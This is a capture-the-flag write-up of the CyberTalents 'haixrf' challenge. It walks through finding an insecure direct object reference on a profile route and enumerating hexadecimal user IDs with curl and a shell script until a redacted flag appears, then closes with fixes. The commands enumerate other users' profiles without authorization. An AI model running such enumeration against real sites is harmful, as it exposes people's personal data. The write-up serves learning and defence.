# haixrf — Web Security Challenge Writeup

- **Platform:** CyberTalents
- **Category:** Web Security
- **Difficulty:** Easy

---

## 1. Challenge Overview

When I opened the `haixrf` challenge, the description mentioned: *"We are haixrf done? Not get me."*

At first glance, the name `haixrf` looks like a play on **CSRF** (Cross-Site Request Forgery), and the note about an unfinished site with "Not get me" nudges me to pay attention to HTTP methods, endpoints, and how the application handles user identifiers and requests.

---

## 2. Initial Reconnaissance

### Step 1: Exploring the Web Application
I started by visiting the challenge URL in my browser:
1. I registered a new account and logged in.
2. Once authenticated, the navigation bar showed a **Profile** link, which took me to a profile page at `/profile/<id>` (for example, `/profile/1b`).
3. Inside the profile page, I saw fields for **Name** and **Email**, along with an **Edit Profile** button.
4. Clicking **Edit Profile** did not trigger any visible action or request in the browser's **Network** tab, which matched the idea of an unfinished front-end feature.

### Step 2: Inspecting the Session and URL Structure
Looking closely at the URL `/profile/1b`, I noticed two interesting details:
- The identifier `1b` is in **hexadecimal** (`0x1b` equals `27` in decimal).
- When I changed the path manually to `/profile/1`, the server returned a different profile (`user_1`) instead of blocking me or returning my own profile.

This immediately pointed toward an **Insecure Direct Object Reference (IDOR)** vulnerability on the `/profile/<id>` endpoint: the server fetches profile data using the `<id>` supplied in the URL without verifying whether the logged-in user is authorized to view that specific profile.

---

## 3. Testing and Automation

### Step 3: Checking Authentication and HTTP Methods with `curl`
Before running an automated loop, I tested logging in via `POST` and fetching `/profile/1` from the terminal to verify how cookies and redirects behaved:

```bash
base="http://<target-instance>.web.cybertalentslabs.com"
curl -i -s -c /tmp/c.txt -L -X POST -d "email=test@test.com&password=1234" "$base/login" | head -n 25
curl -s -b /tmp/c.txt -L "$base/profile/1"
rm -f /tmp/c.txt
```

#### Observed Output (Sanitized)
```text
HTTP/1.1 302 FOUND
Server: nginx/1.27.1
Content-Type: text/html; charset=utf-8
Location: /
Set-Cookie: session=<session_cookie>; HttpOnly; Path=/

HTTP/1.1 405 METHOD NOT ALLOWED
Server: nginx/1.27.1
Allow: GET, HEAD, OPTIONS
```

Followed by the HTML of `/profile/1` showing:
```html
<p id="profile-name">user_1</p>
<p id="profile-email"><redacted>@examble.com</redacted></p>
```

#### What I Learned from This Output
1. The `POST` request to `/login` succeeded and issued a `session` cookie (`302 FOUND` redirecting to `/`).
2. Passing `-L` caused `curl` to follow the `302` redirect to `/` using `POST`, which returned `405 Method Not Allowed` because `/` expects `GET`. Separating the login request (without `-L`) from subsequent `GET` requests avoids noisy `405` responses.
3. Viewing `/profile/1` while authenticated as another user confirmed missing authorization checks on `/profile/<id>`.

### Step 4: Enumerating Profile IDs
Instead of testing IDs one by one by hand, I wrote a small shell script (`enumerate_profiles.sh`) to authenticate, save the session cookie, and query a set of candidate IDs (both decimal and hexadecimal values) while extracting the `profile-name` and `profile-email` elements.

You can find the script in [`enumerate_profiles.sh`](./enumerate_profiles.sh).

```bash
chmod +x enumerate_profiles.sh
./enumerate_profiles.sh "http://<target-instance>.web.cybertalentslabs.com" "test@test.com" "1234"
```

#### Sample Output (Redacted)
```text
=== ID: 0 ===
        <p id="profile-name">user_0</p>
--
        <p id="profile-email"><redacted>@examble.com</redacted></p>
=== ID: 1 ===
        <p id="profile-name">user_1</p>
--
        <p id="profile-email"><redacted>@examble.com</redacted></p>
...
=== ID: 3 ===
        <p id="profile-name">Flag{<REDACTED>}</p>
--
        <p id="profile-email"><redacted>@examble.com</redacted></p>
...
=== ID: 1a ===
        <p id="profile-name">user_26</p>
--
        <p id="profile-email"><redacted>@examble.com</redacted></p>
=== ID: 1b ===
        <p id="profile-name">test</p>
--
        <p id="profile-email">test@test.com</p>
```

---

## 4. Vulnerability Analysis

- **Root Cause:** **IDOR (Broken Object Level Authorization)** in the `/profile/<id>` route. The backend looks up and renders profile records by `<id>` directly from the URL path without checking ownership or access permissions against the authenticated user's session.
- **Interesting Details:**
  - IDs `0`, `1`, `2`, `3`, `4`, `5` followed sequential numbering, while `1a` (`26` in decimal) mapped to `user_26` and `1b` (`27` in decimal) was my newly registered account.
  - Inspecting a specific low-numbered profile (`ID: 3`) exposed sensitive challenge data stored inside the `profile-name` field.

---

## 5. How to Fix It

1. **Enforce Authorization Checks:** On `/profile/<id>`, compare the requested profile owner against the authenticated user's identity (and verify role/admin privileges when appropriate), returning `403 Forbidden` if unauthorized.
2. **Avoid Predictable Sequential IDs Where Appropriate:** Use non-guessable identifiers (such as UUIDs) alongside strict server-side access control—never rely on obscurity alone.
3. **Use Proper HTTP Methods:** Ensure login and state-changing actions only accept their intended HTTP methods and handle redirects cleanly.